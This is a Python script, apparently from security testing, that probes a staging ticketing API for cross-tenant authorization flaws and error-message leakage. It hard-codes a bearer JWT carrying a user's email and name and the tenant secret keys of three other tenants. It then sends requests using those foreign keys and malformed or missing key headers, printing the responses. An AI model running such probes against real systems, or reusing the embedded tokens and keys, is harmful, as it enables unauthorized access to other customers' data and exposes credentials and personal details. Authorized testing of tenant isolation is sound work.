"""
Deep Analysis of Cross-Tenant 500 Errors
The 500 errors may indicate:
1. Server-side validation catching mismatch (good)
2. Potential crash/DOS vector (bad)
3. Error messages leaking info (bad)
"""
import requests
import json

JWT_TOKEN = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6IkRNaEdmT2NPVDQ3ZUN3ekNOWHZLdGxHa3Q2OEIzTzBRIn0.eyJhdWQiOiJiZDQyNzlkYS03ZWE1LTQ3ZDAtODFlZS04M2U5NzI5YmQ5MTEiLCJleHAiOjE3NzA1Nzk1NjksImlhdCI6MTc3MDU3NTk2OSwiaXNzIjoibG9naW4uc3RhZ2luZy1lbnZpc28uaW8iLCJzdWIiOiI4ODU1Y2U0NS1iNzY0LTRhNDctOGQyYy1lNWIxYjIwZDViMWIiLCJqdGkiOiJmODVmZGIyMS1mM2Y3LTRiZGItYWMyYi05Y2I4MTk0ZmY2MDgiLCJhdXRoZW50aWNhdGlvblR5cGUiOiJQQVNTV09SRCIsInR0eSI6ImlkdCIsImVtYWlsIjoiZ2F1Y2hpaXlAaW50aWdyaXRpLm1lIiwiZW1haWxfdmVyaWZpZWQiOnRydWUsInByZWZlcnJlZF91c2VybmFtZSI6ImdhdWNoaWl5QGludGlncml0aS5tZSIsImF0X2hhc2giOiJpSHJ4Y1Jaa1JqRFBlRnh5UkFQZW9RIiwiY19oYXNoIjoiRE54NXZjc1hUNzZWaURxRnFya3JTUSIsImF1dGhfdGltZSI6MTc3MDU3NTk2OCwic2NvcGUiOiJvcGVuaWQgb2ZmbGluZV9hY2Nlc3MiLCJzaWQiOiI5OGRiNzg2MC1hNmY5LTRlNGQtOTk1My0xZDUyNDFkYWRlYTQiLCJ0aWQiOiI0ZGZiMjJkNi01YWMzLTQ4OTItYmZmMi02YWY2NjYwOGZkZTgiLCJndHkiOlsiYXV0aG9yaXphdGlvbl9jb2RlIl0sImxhc3ROYW1lIjoiVEVTVCIsImN1c3RvbTp0d29mYWN0b3IiOmZhbHNlLCJjdXN0b206c3NvX3RlbmFudGlkIjowLCJjdXN0b206dXNlcmlkIjoiOTE1MyIsImN1c3RvbTpsYW5ndWFnZSI6ImVuIiwiY3VzdG9tOmlkZW50aXR5cHJvdmlkZXJpZCI6MCwiZmlyc3ROYW1lIjoiR0FVQ0hJSVkiLCJjdXN0b206dGVuYW50aWQiOiIyNDU5IiwibmFtZSI6IkdBVUNISUlZIFRFU1QiLCJjdXN0b206cGVybWlzc2lvbnMiOiJcdTAwMDEifQ.MWxiymYIyapqeVqozRWRZ56fq4XZTShoOPRAQuVL2PA"

GAUCHI_TENANT_KEY = "0L9t62StCEGkIW5mOu8JvQ=="
OTHER_KEYS = {
    'amusementpark': 'U4UZXl6SHESlNbYGxlKUFw==',
    'attraction': '5hY6TIlFH0iiJspcTpJDIQ==',
    'zoo': 'vY2qzMQBC0WGJR0E8y+C5A=='
}

BASE_URL = "https://api.staging-enviso.io"

def full_test(jwt, tenant_key, endpoint):
    """Get full response details"""
    headers = {
        'Authorization': f'Bearer {jwt}',
        'x-tenantsecretkey': tenant_key,
        'Content-Type': 'application/json'
    }
    resp = requests.get(f'{BASE_URL}{endpoint}', headers=headers, timeout=15)
    return resp.status_code, resp.headers, resp.text

print("=" * 70)
print("ANALYZING 500 ERROR RESPONSES FOR INFO DISCLOSURE")
print("=" * 70)

# Test cross-tenant with full error analysis
for name, key in OTHER_KEYS.items():
    print(f"\n[TEST] Cross-tenant to {name}")
    print("-" * 40)
    status, headers, body = full_test(JWT_TOKEN, key, '/systemcenterapi/v1/applications')
    print(f"Status: {status}")
    print(f"Content-Type: {headers.get('content-type', 'N/A')}")
    print(f"Response Body:")
    try:
        parsed = json.loads(body)
        print(json.dumps(parsed, indent=2)[:500])
    except:
        print(body[:500])

# Also test what happens WITHOUT tenant key header
print("\n" + "=" * 70)
print("TEST: Request WITHOUT x-tenantsecretkey header")
print("=" * 70)
headers_no_tenant = {
    'Authorization': f'Bearer {JWT_TOKEN}',
    'Content-Type': 'application/json'
}
resp = requests.get(f'{BASE_URL}/systemcenterapi/v1/applications', headers=headers_no_tenant, timeout=15)
print(f"Status: {resp.status_code}")
print(f"Body: {resp.text[:500]}")

# Test with empty tenant key
print("\n" + "=" * 70)
print("TEST: Request with EMPTY x-tenantsecretkey")
print("=" * 70)
headers_empty = {
    'Authorization': f'Bearer {JWT_TOKEN}',
    'x-tenantsecretkey': '',
    'Content-Type': 'application/json'
}
resp = requests.get(f'{BASE_URL}/systemcenterapi/v1/applications', headers=headers_empty, timeout=15)
print(f"Status: {resp.status_code}")
print(f"Body: {resp.text[:500]}")

# Test with invalid tenant key format
print("\n" + "=" * 70)
print("TEST: Request with INVALID format tenant key")
print("=" * 70)
headers_invalid = {
    'Authorization': f'Bearer {JWT_TOKEN}',
    'x-tenantsecretkey': 'INVALID_KEY_TEST',
    'Content-Type': 'application/json'
}
resp = requests.get(f'{BASE_URL}/systemcenterapi/v1/applications', headers=headers_invalid, timeout=15)
print(f"Status: {resp.status_code}")
print(f"Body: {resp.text[:500]}")
